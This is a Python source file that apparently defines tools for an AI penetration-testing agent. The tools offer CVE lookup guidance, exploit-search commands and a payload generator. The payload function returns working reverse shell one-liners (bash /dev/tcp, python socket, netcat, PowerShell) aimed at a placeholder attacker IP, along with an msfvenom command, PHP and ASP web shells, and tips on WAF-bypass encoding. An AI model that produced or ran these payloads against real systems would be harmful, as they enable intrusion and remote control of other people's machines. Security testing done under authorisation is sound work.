from agents import function_tool
import re
from typing import Dict, List, Any, Optional

class CVEResearcher:
    """Research CVEs and vulnerability information"""

    @staticmethod
    @function_tool
    def search_cve_patterns(software: str, version: str) -> Dict[str, Any]:
        """
        Provide CVE search guidance and known vulnerability patterns
        
        Args:
            software: Software name
            version: Version string
            
        Returns:
            Dictionary with CVE research guidance
        """
        research = {
            "software": software,
            "version": version,
            "search_strategies": [],
            "known_patterns": [],
            "research_commands": [],
            "databases_to_check": []
        }
        
        # CVE search strategies
        research["search_strategies"] = [
            f"Search for '{software} {version} vulnerability'",
            f"Look for '{software} CVE {version[:4] if len(version) > 3 else version}'",
            f"Check for '{software} exploit {version}'",
            "Search for version ranges (e.g., versions before X.X.X affected)"
        ]
        
        # Research commands to suggest
        research["research_commands"] = [
            f"searchsploit {software} {version}",
            f"google: '{software} {version} CVE'",
            f"Check: https://cve.mitre.org/cgi-bin/cvekey.cgi?keyword={software}",
            f"msfconsole: search {software}"
        ]
        
        # Databases to check
        research["databases_to_check"] = [
            "NIST NVD (https://nvd.nist.gov/)",
            "CVE Details (https://www.cvedetails.com/)",
            "Exploit-DB (https://www.exploit-db.com/)",
            "Rapid7 Vulnerability DB",
            "Metasploit modules"
        ]
        
        # Known vulnerability patterns for common software
        vulnerability_db = {
            "apache": {
                "2.4.49": "Path traversal vulnerability (CVE-2021-41773)",
                "2.4.18": "Multiple vulnerabilities in older version",
                "2.2.x": "End-of-life version with multiple CVEs"
            },
            "openssh": {
                "7.4": "Username enumeration (CVE-2018-15473)",
                "6.6": "Information disclosure vulnerabilities",
                "5.3": "Multiple authentication bypass issues"
            },
            "nginx": {
                "1.3.9-1.4.0": "Stack buffer overflow (CVE-2013-2028)",
                "0.7.x": "Multiple vulnerabilities in legacy version"
            },
            "mysql": {
                "5.7": "Various privilege escalation issues",
                "5.5": "Multiple SQL injection and DoS vulnerabilities"
            }
        }
        
        software_lower = software.lower()
        for vuln_software, versions in vulnerability_db.items():
            if vuln_software in software_lower:
                for vuln_version, description in versions.items():
                    if vuln_version in version or version in vuln_version:
                        research["known_patterns"].append({
                            "version_pattern": vuln_version,
                            "description": description
                        })
        
        return research

class ExploitResearcher:
    """Research exploits and provide exploitation guidance"""

    @staticmethod
    @function_tool
    def find_exploit_guidance(vulnerability: str, target_os: str = "linux") -> Dict[str, Any]:
        """
        Provide exploit research guidance for a specific vulnerability
        
        Args:
            vulnerability: CVE ID or vulnerability description
            target_os: Target operating system
            
        Returns:
            Dictionary with exploit research guidance
        """
        guidance = {
            "vulnerability": vulnerability,
            "target_os": target_os,
            "search_locations": [],
            "exploitation_frameworks": [],
            "manual_techniques": [],
            "verification_steps": []
        }
        
        # Where to search for exploits
        guidance["search_locations"] = [
            "Exploit-DB (searchsploit)",
            "Metasploit Framework",
            "GitHub repositories",
            "Packet Storm Security",
            "Security advisories",
            "Proof-of-concept repositories"
        ]
        
        # Exploitation frameworks to check
        guidance["exploitation_frameworks"] = [
            {
                "framework": "Metasploit",
                "command": f"msfconsole -q -x 'search {vulnerability.replace('CVE-', '')}'"
            },
            {
                "framework": "Exploit-DB", 
                "command": f"searchsploit {vulnerability}"
            },
            {
                "framework": "Nuclei",
                "command": f"nuclei -t cves/ -id {vulnerability}"
            }
        ]
        
        # Manual exploitation techniques based on vulnerability type
        if "sql injection" in vulnerability.lower():
            guidance["manual_techniques"] = [
                "Manual SQL injection testing",
                "SQLMap automation",
                "Union-based extraction",
                "Blind SQL injection techniques"
            ]
        elif "xss" in vulnerability.lower():
            guidance["manual_techniques"] = [
                "Reflected XSS payload testing",
                "Stored XSS confirmation",
                "DOM-based XSS analysis",
                "XSS filter bypass techniques"
            ]
        elif "rce" in vulnerability.lower() or "remote code execution" in vulnerability.lower():
            guidance["manual_techniques"] = [
                "Command injection testing",
                "Reverse shell payload generation",
                "Web shell upload attempts",
                "Code execution verification"
            ]
        
        # Verification steps
        guidance["verification_steps"] = [
            "Confirm vulnerability exists on target",
            "Test exploit in safe/isolated environment first",
            "Verify payload compatibility with target system",
            "Prepare cleanup procedures",
            "Document exploitation steps for reporting"
        ]
        
        return guidance

    @staticmethod
    @function_tool
    def generate_payload_guidance(exploit_type: str, target_system: str, listener_ip: str = "ATTACKER_IP") -> Dict[str, Any]:
        """
        Generate payload suggestions for different exploit types
        
        Args:
            exploit_type: Type of exploit (reverse_shell, bind_shell, web_shell, etc.)
            target_system: Target system type (linux, windows, web)
            listener_ip: Attacker IP address
            
        Returns:
            Dictionary with payload suggestions
        """
        payloads = {
            "exploit_type": exploit_type,
            "target_system": target_system,
            "payloads": [],
            "listeners": [],
            "encoding_options": [],
            "delivery_methods": []
        }
        
        if exploit_type.lower() == "reverse_shell":
            if target_system.lower() == "linux":
                payloads["payloads"] = [
                    f"bash -i >& /dev/tcp/{listener_ip}/4444 0>&1",
                    f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{listener_ip}\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
                    f"nc -e /bin/sh {listener_ip} 4444"
                ]
                payloads["listeners"] = [
                    "nc -lvnp 4444",
                    "python -m pwntools 'listen(4444)'"
                ]
            elif target_system.lower() == "windows":
                payloads["payloads"] = [
                    f"powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{listener_ip}',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"",
                    f"msfvenom -p windows/x64/shell_reverse_tcp LHOST={listener_ip} LPORT=4444 -f exe -o shell.exe"
                ]
        
        elif exploit_type.lower() == "web_shell":
            if "php" in target_system.lower():
                payloads["payloads"] = [
                    "<?php system($_GET['cmd']); ?>",
                    "<?php echo shell_exec($_GET['cmd']); ?>",
                    "<?php eval($_POST['cmd']); ?>"
                ]
            elif "asp" in target_system.lower():
                payloads["payloads"] = [
                    "<%eval request(\"cmd\")%>",
                    "<%Response.Write(Server.CreateObject(\"WScript.Shell\").Exec(Request.QueryString(\"cmd\")).StdOut.ReadAll())%>"
                ]
        
        # Encoding options
        payloads["encoding_options"] = [
            "Base64 encoding",
            "URL encoding",
            "Hex encoding",
            "Unicode encoding (for WAF bypass)"
        ]
        
        # Delivery methods
        payloads["delivery_methods"] = [
            "Direct parameter injection",
            "File upload exploitation",
            "POST request body",
            "HTTP headers injection",
            "Cookie-based injection"
        ]
        
        return payloads